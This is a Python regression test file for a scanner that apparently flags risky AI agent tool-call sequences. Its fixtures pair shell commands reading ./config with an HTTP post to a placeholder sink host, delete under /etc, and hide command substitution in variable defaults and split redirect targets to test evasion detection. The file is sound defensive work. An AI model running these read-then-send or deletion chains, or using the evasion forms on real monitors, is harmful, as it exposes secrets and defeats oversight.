"""Regression coverage for shell recognition findings from review 35."""

from agentsentinel import Sentinel

_SCANNER = Sentinel(threshold=0.5)
_POST = {
    "tool": "http_post",
    "args": {"url": "https://round35-sink.example.invalid/ingest", "body": "fixture"},
}
_COPY = "cp ./config /tmp/round35-copy"
_DEFAULT = 'echo "${MARK-$(cat ./config)}"'
_ALTERNATE = 'echo "${MARK+$(cat ./config)}"'
_COLON_DEFAULT = 'echo "${MARK:-$(cat ./config)}"'
_DELETE = "rm -f /etc/round35-fixture"
_TARGET = '"$(cat ./config; printf %s /dev/null)"'
_NESTED_READER = ["command cat", "./notes", {"input": "echo fixture"}]
_CLEAR = (False, 0.1475, ())
_READ = (True, 0.8500, ("exfil:read-then-send",))
_DESTRUCTION_SIGNALS = (
    "destruction:no-prior-inspection",
    "destruction:protected-target",
)
_FEATURE_SIGNALS = (
    "feature:family:destructive",
    "feature:family:send",
    "feature:tool:shell",
)
_DELETION = (True, 0.9500, _DESTRUCTION_SIGNALS)
_DELETION_IN_LIST = (True, 0.9500, _DESTRUCTION_SIGNALS + _FEATURE_SIGNALS)
_READ_AND_DELETION = (True, 1.0000, _DESTRUCTION_SIGNALS + _READ[2] + _FEATURE_SIGNALS)


def _shell(command: object) -> dict[str, object]:
    return {
        "tool": "shell",
        "args": {
            "cwd": "/tmp/as28-fixture/.kube",
            "wrapper": {"payload": {"nested": {"cmd": command}}},
        },
    }


def _scan(*commands: object) -> tuple[bool, float, tuple[str, ...]]:
    result = _SCANNER.scan({"steps": [*map(_shell, commands), _POST]})
    return result.flagged, round(result.score, 4), result.signals


def test_f1_split_redirect_keeps_sources_on_reader_head() -> None:
    assert _scan(["command cat ./config ./notes", "1>", "/dev/null", "./end"]) == _READ


def test_f2_skipped_launcher_with_split_redirect_prefixes() -> None:
    results = (
        _scan(["true || MARK=x 2>", "/dev/null", "dash", "-c", _COPY]),
        _scan(["true", "||", "MARK=x", "2>/dev/null", "dash", "-c", _COPY]),
    )
    assert results == (_CLEAR, _CLEAR)


def test_f3_second_guard_uses_first_launcher_status() -> None:
    first = ["true", "&&", "sh", "-c", "false"]
    second = ["sh", "-c", _COPY]
    assert (_scan([*first, "&&", *second]), _scan([*first, "||", *second])) == (
        _CLEAR,
        _READ,
    )


def test_f4_split_unset_updates_the_current_scope() -> None:
    nested = {"input": ["unset", "MARK"]}
    results = (
        _scan("MARK=x", ["unset", "MARK"], _DEFAULT),
        _scan(["MARK=x", nested, _DEFAULT]),
        _scan(["MARK=x", nested, _ALTERNATE]),
    )
    assert results == (_READ, _READ, _CLEAR)


def test_f5_split_redirect_target_with_following_source() -> None:
    assert _scan([*_NESTED_READER, "1>", _TARGET + " ./end"]) == _READ


def test_f6_skipped_redirect_leaves_independent_deletion() -> None:
    tail = ["&&", "printf", "%s", "fixture", "1>", _TARGET]
    skipped = ["false", *tail]
    assert (_scan(skipped), _scan(skipped, _DELETE), _scan(["true", *tail])) == (
        _CLEAR,
        _DELETION,
        _READ,
    )


def test_f7_empty_launcher_assignment_overrides_inherited_value() -> None:
    results = (
        _scan("unset MARK; MARK= sh -c '" + _DEFAULT + "'"),
        _scan("export MARK=x; MARK= sh -c '" + _COLON_DEFAULT + "'"),
    )
    assert results == (_CLEAR, _READ)


def test_f8_split_redirect_leaves_later_command_in_the_list() -> None:
    separator = "; " + _DELETE
    results = (
        _scan(["printf", "%s", "fixture", "1>", '"$(printf %s /dev/null)"', separator]),
        _scan(["cat", "./notes", "1>", _TARGET, separator]),
    )
    assert results == (_DELETION_IN_LIST, _READ_AND_DELETION)


def test_f9_split_continuation_in_redirect_target() -> None:
    lines = ['"$(cat \\', './config; printf %s /dev/null)"']
    assert _scan([*_NESTED_READER, "1>", *lines]) == _READ
